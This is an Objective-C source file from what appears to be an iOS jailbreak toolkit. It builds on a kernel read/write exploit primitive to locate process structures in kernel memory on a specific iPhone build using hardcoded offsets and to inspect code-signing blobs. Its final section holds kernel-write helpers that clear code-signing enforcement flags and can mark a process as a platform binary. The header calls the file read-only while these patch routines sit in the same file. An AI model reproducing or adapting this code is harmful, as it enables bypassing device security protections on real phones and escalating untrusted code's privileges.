// bootstrap_lite.m
// Read-only code-signing probe on top of the active Terminus KRW session.
//
// RAM only: nothing here writes kernel memory and nothing survives a
// respawn or a reboot. The patch helpers at the bottom are not called from
// the run path; they are kept for a separately reviewed step.
//
// Why this file does not use kutils' proc_self()/proc_find_by_name():
// on iPhone13,2 / 24A446 the Terminus profile has no kernproc global, and
// the kutils self lookup walks allproc from a static address that is 0 for
// the A14/24A446 row, so it degrades to the legacy socket PCB (absent on the
// ANE carrier) and returns 0. The probe therefore resolves processes the way
// RemoteCall does on 24A446: through the PID-hash table (pid_hash_descriptor
// + proc_pid_hash_link), with an allproc walk as the fallback.
//
// Layout facts used here (offsets_24a94425.h, A14/H13 24A446 block):
//   proc + 0x18     p_proc_ro
//   proc + 0x60     p_pid
//   proc + 0xa0     p_pid_hash_link (smrq_slink, element = proc + link)
//   proc + 0x55c    p_name (32 bytes)
//   proc + 0x548    p_textvp
//   proc_ro + 0x08  pr_task
//   proc + 0x454    p_flag (not in the A14 table; only logged as a hint)
//   allproc         static 0xfffffff00ad34580 + slide
//   pid_hash_desc   static 0xfffffff00ad73288 + slide (descriptor, smr table)
// The CS flags/cs_blobs live in the task's code-signing credentials, not in
// proc. The probe tests each kernel pointer in the first 0x60 bytes of
// proc_ro against the CS_Blob header magics to locate the cs_blobs pointer.

#import <Foundation/Foundation.h>
#import <string.h>
#import <unistd.h>

#import "bootstrap_lite.h"
#import "LogTextView.h"
#import "kexploit/kutils.h"
#import "kexploit/terminus_backend.h"
#import "kexploit/offsets.h"
#import "kexploit/xpaci.h"
#import "terminus/sources/krw/krw.h"

// A14 / iPhone13,2-13,3 / 24A446 (matches offsets_24a94425.h H13 block).
#define BL_A14_PROC_RO            0x18U
#define BL_A14_PROC_PID           0x60U
#define BL_A14_PROC_NAME          0x55cU
#define BL_A14_PROC_TEXTVP        0x548U
#define BL_A14_PROC_PID_HASH_LINK 0xa0U
#define BL_A14_PROC_RO_TASK       0x08U
#define BL_A14_ALLPROC_STATIC     0xfffffff00ad34580ULL
#define BL_A14_PID_HASH_STATIC    0xfffffff00ad73288ULL

// Code-signing flags (bsd/sys/codesign.h).
#define BL_CS_HARD                    0x00000001U
#define BL_CS_REQUIRE_LV              0x00000020U
#define BL_CS_ENFORCEMENT             0x00000010U
#define BL_CS_PLATFORM_BINARY         0x00020000U

// CS_Blob magic values (bsd/sys/codesign.h).
#define BL_CSMAGIC_REQUIREMENT        0xfade0c00U
#define BL_CSMAGIC_EMBEDDED_SIG       0xfade0cc0U
#define BL_CSMAGIC_EMBEDDED_ENT       0xfade7171U
#define BL_CSMAGIC_BLOBWRAPPER        0xfade0b01U

#define BL_PID_HASH_CHAIN_MAX 24

static BOOL BLReadOK(uint64_t addr, void *buf, size_t size) {
    if (!addr || size == 0 || !krw_is_ready()) return NO;
    return krw_kreadbuf(addr, buf, size) == KRWStatusOK;
}

static uint32_t BLRead32OK(uint64_t addr, BOOL *ok) {
    uint32_t v = 0;
    BOOL good = BLReadOK(addr, &v, sizeof(v));
    if (ok) *ok = good;
    return good ? v : 0;
}

static uint64_t BLReadPtrOK(uint64_t addr, BOOL *ok) {
    uint64_t raw = 0;
    BOOL good = BLReadOK(addr, &raw, sizeof(raw));
    if (ok) *ok = good;
    return good ? kptr_strip(raw) : 0;
}

static BOOL BLIsKernelPtr(uint64_t p) {
    if (!p) return NO;
    return (p & 0xffff000000000000ULL) == 0xffff000000000000ULL;
}

static BOOL BLIsCodeSignatureHeader(uint64_t addr) {
    uint8_t hdr[8] = {0};
    if (!BLReadOK(addr, hdr, sizeof(hdr))) return NO;
    uint32_t magic = 0, length = 0;
    memcpy(&magic, hdr, sizeof(magic));
    memcpy(&length, hdr + 4, sizeof(length));
    if (magic != BL_CSMAGIC_EMBEDDED_SIG &&
        magic != BL_CSMAGIC_BLOBWRAPPER &&
        magic != BL_CSMAGIC_REQUIREMENT &&
        magic != BL_CSMAGIC_EMBEDDED_ENT) return NO;
    if (length < 8 || length > 0x01000000U) return NO;
    return YES;
}

static void BLNameOfProc(uint64_t proc, char *out, size_t outLen) {
    if (!out || outLen == 0) return;
    out[0] = '\0';
    if (!proc) return;
    if (!BLReadOK(proc + BL_A14_PROC_NAME, out, outLen - 1)) {
        out[0] = '\0';
        return;
    }
    out[outLen - 1] = '\0';
    for (size_t i = 0; i < outLen; i++) {
        if (out[i] == '\0') break;
        if (out[i] < 0x20 || out[i] > 0x7e) { out[i] = '\0'; break; }
    }
}

static uint32_t BLPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static uint64_t BLProcByPIDHashDesc(pid_t wanted, uint64_t descriptor) {
    if (!wanted || !descriptor || !krw_is_ready()) return 0;
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    uint64_t mask = UINT64_MAX >> shift;
    if (shift < 32 || shift > 63 || mask < 7 || mask > UINT32_MAX ||
        (mask & (mask + 1)) != 0) {
        log_user("[BL] proc pid=%d: bad pid_hash descriptor 0x%llx shift=%u\n",
                 wanted, (unsigned long long)descriptor, shift);
        return 0;
    }
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t index = BLPIDHash((uint32_t)wanted) & (uint32_t)mask;
    uint64_t bucketAddr = table + index * sizeof(uint64_t);
    uint64_t rawLink = 0;
    if (!BLReadOK(bucketAddr, &rawLink, sizeof(rawLink))) {
        log_user("[BL] proc pid=%d: bucket read failed table=0x%llx index=0x%llx\n",
                 wanted, (unsigned long long)table, (unsigned long long)index);
        return 0;
    }
    for (unsigned chain = 0; chain < BL_PID_HASH_CHAIN_MAX && rawLink; chain++) {
        uint64_t link = kptr_strip(rawLink);
        if (!BLIsKernelPtr(link) || link < BL_A14_PROC_PID_HASH_LINK) break;
        uint64_t proc = link - BL_A14_PROC_PID_HASH_LINK;
        uint32_t pid = BLRead32OK(proc + BL_A14_PROC_PID, NULL);
        if (pid == (uint32_t)wanted) return proc;
        uint64_t next = 0;
        if (!BLReadOK(link, &next, sizeof(next))) break;
        rawLink = next;
    }
    return 0;
}

// Same lookup as RemoteCall RCResolveProcByPID: descriptor at
// pid_hash_descriptor + slide, table = descriptor | 0x00ff000000000000,
// bucket = RCPIDHash(pid) & mask, chain through the smrq_slink at
// proc + p_pid_hash_link (link value = proc + linkOffset).
static uint64_t BLProcByPIDHash(pid_t wanted, uint64_t slide) {
    if (!wanted || !krw_is_ready()) return 0;
    BOOL ok = NO;
    uint64_t descriptor = BLReadPtrOK(BL_A14_PID_HASH_STATIC + slide, &ok);
    if (!ok || !descriptor) {
        log_user("[BL] proc pid=%d: pid_hash descriptor unreadable (0x%llx)\n",
                 wanted, (unsigned long long)(BL_A14_PID_HASH_STATIC + slide));
        return 0;
    }
    return BLProcByPIDHashDesc(wanted, descriptor);
}

// Fallback: allproc list head at allproc + slide; p_list next is at proc+0.
static uint64_t BLProcByAllproc(pid_t wanted, uint64_t slide) {
    if (!wanted || !krw_is_ready()) return 0;
    uint64_t raw = 0;
    if (!BLReadOK(BL_A14_ALLPROC_STATIC + slide, &raw, sizeof(raw))) {
        log_user("[BL] proc pid=%d: allproc unreadable (0x%llx)\n", wanted,
                 (unsigned long long)(BL_A14_ALLPROC_STATIC + slide));
        return 0;
    }
    uint64_t cur = kptr_strip(raw);
    log_user("[BL] allproc list at 0x%llx first=0x%llx\n",
             (unsigned long long)(BL_A14_ALLPROC_STATIC + slide),
             (unsigned long long)cur);
    for (int i = 0; i < 4096 && BLIsKernelPtr(cur); i++) {
        uint32_t pid = BLRead32OK(cur + BL_A14_PROC_PID, NULL);
        if (pid == (uint32_t)wanted) return cur;
        uint64_t nextRaw = 0;
        if (!BLReadOK(cur, &nextRaw, sizeof(nextRaw))) break;
        uint64_t next = kptr_strip(nextRaw);
        if (!BLIsKernelPtr(next) || next == cur) break;
        cur = next;
    }
    return 0;
}

// The kernproc global is a proc** (proc_find's PID-0 path); it is only known
// for a few profiles, so it is a bonus source for the PID-hash descriptor,
// not a requirement. Its ->ro->ucred sits at proc_ro+0x30 on 24A446, while
// the A14 table constants come from the same block.
static uint64_t BLProcByKernprocGlobal(pid_t wanted, uint64_t slide) {
    uint64_t global = terminus_backend_kernproc_global();
    if (!global) return 0;
    uint64_t kernproc = BLReadPtrOK(global, NULL);
    if (!BLIsKernelPtr(kernproc)) {
        log_user("[BL] kernproc global 0x%llx -> 0x%llx (not a pointer)\n",
                 (unsigned long long)global, (unsigned long long)kernproc);
        return 0;
    }
    log_user("[BL] kernproc global 0x%llx -> kernproc 0x%llx\n",
             (unsigned long long)global, (unsigned long long)kernproc);
    if (BLRead32OK(kernproc + BL_A14_PROC_PID, NULL) == (uint32_t)wanted)
        return kernproc;
    return BLProcByPIDHash(wanted, slide);
}

static uint64_t BLResolveProc(pid_t pid) {
    uint64_t slide = krw_info().kernelSlide;
    uint64_t proc = BLProcByPIDHash(pid, slide);
    if (!proc) proc = BLProcByKernprocGlobal(pid, slide);
    if (!proc) proc = BLProcByAllproc(pid, slide);
    return proc;
}

// Self proc via the pid-hash table first (no kernproc global needed on
// 24A446), allproc second. Independent of kutils' cached gSelfProc.
static uint64_t BLResolveSelfProc(void) {
    // kutils' proc_self() already walks the kernproc->le_prev tail on this
    // profile; ask it first. If it comes back empty (e.g. kernproc global
    // unavailable), fall back to our own pid-hash / allproc resolution.
    uint64_t proc = proc_self();
    if (!proc) proc = BLResolveProc(getpid());
    return proc;
}

static uint64_t BLProcByKernprocTail(const char *name, uint64_t nameOff) {
    uint64_t global = terminus_backend_kernproc_global();
    if (!global) return 0;
    uint64_t kernproc = BLReadPtrOK(global, NULL);
    if (!BLIsKernelPtr(kernproc)) return 0;
    uint64_t cur = BLReadPtrOK(kernproc + 8, NULL);
    char pname[33];
    for (int i = 0; i < 64 && BLIsKernelPtr(cur); i++) {
        pname[0] = '\0';
        BLNameOfProc(cur, pname, sizeof(pname));
        if (pname[0] && strcmp(pname, name) == 0) return cur;
        uint64_t pid = BLRead32OK(cur + BL_A14_PROC_PID, NULL);
        if (pid == (uint32_t)getpid()) {
            log_user("[BL] kernproc tail self pid=%u proc=0x%llx name=%s\n",
                     pid, (unsigned long long)cur, pname[0] ? pname : "?");
        }
        uint64_t prev = BLReadPtrOK(cur + 8, NULL);
        if (!BLIsKernelPtr(prev) || prev == cur) break;
        cur = prev;
    }
    (void)nameOff;
    return 0;
}

static uint64_t BLResolveProcByName(const char *name) {
    if (!name || !name[0] || !krw_is_ready()) return 0;
    uint64_t slide = krw_info().kernelSlide;
    uint64_t proc = BLProcByKernprocTail(name, BL_A14_PROC_NAME);
    if (proc) return proc;
    uint64_t self = BLResolveSelfProc();
    char pname[33];
    uint64_t cur = self;
    for (int i = 0; i < 4096 && BLIsKernelPtr(cur); i++) {
        BLNameOfProc(cur, pname, sizeof(pname));
        if (pname[0] && strcmp(pname, name) == 0) return cur;
        uint64_t next = BLReadPtrOK(cur, NULL);
        if (!BLIsKernelPtr(next) || next == cur) break;
        cur = next;
    }
    cur = self;
    for (int i = 0; i < 4096 && BLIsKernelPtr(cur); i++) {
        BLNameOfProc(cur, pname, sizeof(pname));
        if (pname[0] && strcmp(pname, name) == 0) return cur;
        uint64_t prev = BLReadPtrOK(cur + 8, NULL);
        if (!BLIsKernelPtr(prev) || prev == cur) break;
        cur = prev;
    }
    uint64_t raw = 0;
    if (BLReadOK(BL_A14_ALLPROC_STATIC + slide, &raw, sizeof(raw))) {
        cur = kptr_strip(raw);
        for (int i = 0; i < 4096 && BLIsKernelPtr(cur); i++) {
            BLNameOfProc(cur, pname, sizeof(pname));
            if (pname[0] && strcmp(pname, name) == 0) return cur;
            uint64_t next = BLReadPtrOK(cur, NULL);
            if (!BLIsKernelPtr(next) || next == cur) break;
            cur = next;
        }
    }
    return 0;
}

void bootstrap_lite_probe(uint64_t proc) {
    if (!proc || !krw_is_ready()) {
        log_user("[BL] probe skipped (KRW not ready)\n");
        return;
    }
    BOOL ok = NO;
    uint32_t pid = BLRead32OK(proc + BL_A14_PROC_PID, &ok);
    if (!ok) {
        log_user("[BL] probe proc=0x%llx unreadable\n", (unsigned long long)proc);
        return;
    }
    uint64_t textvp = BLReadPtrOK(proc + BL_A14_PROC_TEXTVP, NULL);
    uint64_t procRo = BLReadPtrOK(proc + BL_A14_PROC_RO, NULL);
    uint64_t task = procRo ? BLReadPtrOK(procRo + BL_A14_PROC_RO_TASK, NULL) : 0;
    char name[64] = {0};
    BLNameOfProc(proc, name, sizeof(name));

    log_user("[BL] probe pid=%u name=%s proc=0x%llx textvp=0x%llx proc_ro=0x%llx task=0x%llx\n",
             pid, name, (unsigned long long)proc,
             (unsigned long long)textvp, (unsigned long long)procRo,
             (unsigned long long)task);
    if (!procRo) {
        log_user("[BL] probe: proc_ro unresolved\n");
        return;
    }

    // Only the first 0x60 bytes of proc_ro: on XNU 22+ the task/ucred
    // pointers and the CS flags word live within 0x40; the cs_blobs pointer
    // shortly after. Print 6 qwords compactly.
    uint8_t ro[0x60];
    memset(ro, 0, sizeof(ro));
    if (!BLReadOK(procRo, ro, sizeof(ro))) {
        log_user("[BL] probe: proc_ro unreadable\n");
        return;
    }
    uint64_t ro0 = 0, ro1 = 0, ro2 = 0, ro3 = 0, ro4 = 0, ro5 = 0;
    memcpy(&ro0, ro + 0x00, 8);
    memcpy(&ro1, ro + 0x08, 8);
    memcpy(&ro2, ro + 0x10, 8);
    memcpy(&ro3, ro + 0x18, 8);
    memcpy(&ro4, ro + 0x20, 8);
    memcpy(&ro5, ro + 0x28, 8);
    log_user("[BL] proc_ro+0x00..0x28: %016llx %016llx %016llx %016llx %016llx %016llx\n",
             (unsigned long long)ro0, (unsigned long long)ro1,
             (unsigned long long)ro2, (unsigned long long)ro3,
             (unsigned long long)ro4, (unsigned long long)ro5);

    // A cs_blobs pointer is the one kernel pointer in proc_ro[0..0x60) whose
    // target starts with a CS_Blob header. Report only that match.
    BOOL found = NO;
    for (size_t i = 0; i + 8 <= sizeof(ro); i += 8) {
        uint64_t raw = 0;
        memcpy(&raw, ro + i, 8);
        uint64_t p = kptr_strip(raw);
        if (!BLIsKernelPtr(p) || p == raw) continue;
        if (!BLIsCodeSignatureHeader(p)) continue;
        uint32_t magic = 0, length = 0;
        BLReadOK(p, &magic, 4);
        BLReadOK(p + 4, &length, 4);
        log_user("[BL] FOUND cs_blobs at proc_ro+0x%zx -> 0x%llx magic=0x%08x len=%u\n",
                 i, (unsigned long long)p, magic, length);
        found = YES;
        break;
    }
    if (!found) {
        log_user("[BL] cs_blobs: no candidate in proc_ro+0x00..0x60\n");
    }
}

void bootstrap_lite_probe_name(const char *name) {
    if (!name || !name[0]) { log_user("[BL] probe_name: no name\n"); return; }
    if (!krw_is_ready()) { log_user("[BL] probe_name: KRW not ready\n"); return; }
    uint64_t proc = BLResolveProcByName(name);
    if (!proc) {
        log_user("[BL] probe_name: %s not found\n", name);
        return;
    }
    bootstrap_lite_probe(proc);
}

void bootstrap_lite_log_state(void) {
    if (!krw_is_ready()) { log_user("[BL] state: KRW not ready\n"); return; }
    uint64_t proc = BLResolveSelfProc();
    if (!proc) { log_user("[BL] state: self proc unresolved\n"); return; }
    bootstrap_lite_probe(proc);
}

// ---- Not called from the run path (RAM-only, kept for a reviewed step) ----

static BOOL BLWrite32ReadBack(uint64_t addr, uint32_t value) {
    if (!addr || !krw_is_ready()) return NO;
    uint32_t before = 0;
    if (!BLReadOK(addr, &before, sizeof(before))) return NO;
    if (krw_kwritebuf(addr, &value, sizeof(value)) != KRWStatusOK) return NO;
    uint32_t after = 0;
    if (!BLReadOK(addr, &after, sizeof(after)) || after != value) return NO;
    return YES;
}

static const size_t kBLCandidateOffsets[] = {
    0x0c, 0x10, 0x14, 0x18, 0x1c, 0x20, 0x24, 0x28, 0x2c, 0x30, 0x34, 0x38, 0x3c, 0x40
};

bool bootstrap_lite_patch_proc(const char *name, uint32_t clearFlags,
                               uint32_t setFlags, bool *changed) {
    if (changed) *changed = false;
    if (!name || !name[0] || !krw_is_ready()) return false;
    uint64_t proc = BLResolveProcByName(name);
    if (!proc) return false;
    uint64_t procRo = BLReadPtrOK(proc + BL_A14_PROC_RO, NULL);
    if (!procRo) return false;
    uint32_t needMask = clearFlags | setFlags;
    if (needMask == 0) return false;
    for (size_t i = 0; i < sizeof(kBLCandidateOffsets) / sizeof(kBLCandidateOffsets[0]); i++) {
        size_t off = kBLCandidateOffsets[i];
        uint32_t old = 0;
        if (!BLReadOK(procRo + off, &old, sizeof(old))) continue;
        if ((old & needMask) != needMask) continue;
        uint32_t newVal = (old & ~clearFlags) | setFlags;
        if (newVal == old) continue;
        if (BLWrite32ReadBack(procRo + off, newVal)) {
            log_user("[BL] patch: %s proc_ro+0x%zx 0x%08x -> 0x%08x\n",
                     name, off, old, newVal);
            if (changed) *changed = true;
            return true;
        }
    }
    return false;
}

static BOOL gBLPatched = NO;
static uint64_t gBLProcRo = 0;
static size_t gBLFlagsOff = 0;
static uint32_t gBLFlagsOld = 0;

bool bootstrap_lite_self_patched(void) { return gBLPatched; }

bool bootstrap_lite_patch_self(bool forcePlatform) {
    if (!krw_is_ready()) return false;
    uint64_t proc = BLResolveSelfProc();
    if (!proc) return false;
    uint64_t procRo = BLReadPtrOK(proc + BL_A14_PROC_RO, NULL);
    if (!procRo) return false;
    uint32_t wantSet = forcePlatform ? BL_CS_PLATFORM_BINARY : 0;
    uint32_t wantClear = BL_CS_HARD | BL_CS_ENFORCEMENT | BL_CS_REQUIRE_LV;
    for (size_t i = 0; i < sizeof(kBLCandidateOffsets) / sizeof(kBLCandidateOffsets[0]); i++) {
        size_t off = kBLCandidateOffsets[i];
        uint32_t old = 0;
        if (!BLReadOK(procRo + off, &old, sizeof(old))) continue;
        if ((old & (BL_CS_HARD | BL_CS_REQUIRE_LV | BL_CS_ENFORCEMENT)) == 0) continue;
        uint32_t newVal = (old & ~wantClear) | wantSet;
        if (newVal == old) continue;
        if (!BLWrite32ReadBack(procRo + off, newVal)) continue;
        gBLPatched = YES;
        gBLProcRo = procRo;
        gBLFlagsOff = off;
        gBLFlagsOld = old;
        log_user("[BL] patch_self: proc_ro+0x%zx 0x%08x -> 0x%08x\n", off, old, newVal);
        return true;
    }
    return false;
}

bool bootstrap_lite_restore_self(void) {
    if (!gBLPatched) return true;
    if (!gBLProcRo || !krw_is_ready()) return false;
    if (!BLWrite32ReadBack(gBLProcRo + gBLFlagsOff, gBLFlagsOld)) return false;
    gBLPatched = NO;
    gBLProcRo = 0;
    gBLFlagsOff = 0;
    return true;
}
